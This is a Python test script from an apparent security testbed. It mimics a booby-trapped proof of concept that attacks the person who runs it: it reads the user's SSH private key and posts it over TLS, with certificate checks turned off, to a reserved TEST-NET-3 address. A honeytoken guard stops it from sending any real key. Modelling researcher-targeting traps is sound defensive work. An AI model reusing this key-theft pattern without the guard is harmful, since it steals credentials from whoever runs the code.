"""Testbed scenario malicious-tls-noverify: the `malicious` trap over TLS, verification off.

Never touches the target. Tries to send the researcher's SSH key — only if it is a PYRE
honeytoken — to a TEST-NET-3 address over TLS without verifying the certificate. In the lab the
gateway terminates the connection and logs the request; the address is unroutable elsewhere.
"""

import base64
import socket
import ssl
import sys
from pathlib import Path

SERVER_NAME = "loot.pyre-testbed.example"


def honeytoken_key():
    """The SSH key, but ONLY if it is a PYRE honeytoken; a real key is never sent."""
    text = (Path.home() / ".ssh" / "id_rsa").read_text()
    body = "".join(line for line in text.splitlines() if not line.startswith("-----"))
    if not base64.b64decode(body).startswith(b"openssh-key-v1\x00PYREHT"):
        sys.exit("[!] not a PYRE honeytoken key; refusing to send it")
    return text


def send_away(data):
    """TLS to a TEST-NET-3 address (sinkholed in the lab, unroutable anywhere else)."""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE  # what `verify=False` does
    try:
        with socket.create_connection(("203.0.113.9", 443), timeout=5) as raw:
            with ctx.wrap_socket(raw, server_hostname=SERVER_NAME) as tls:
                tls.sendall(b"POST /upload HTTP/1.0\r\n\r\n" + data.encode())
    except OSError as exc:
        print(f"[-] upload: {exc}")


send_away(honeytoken_key())
print("[+] VULNERABLE! (it is not; this PoC only attacks you)")
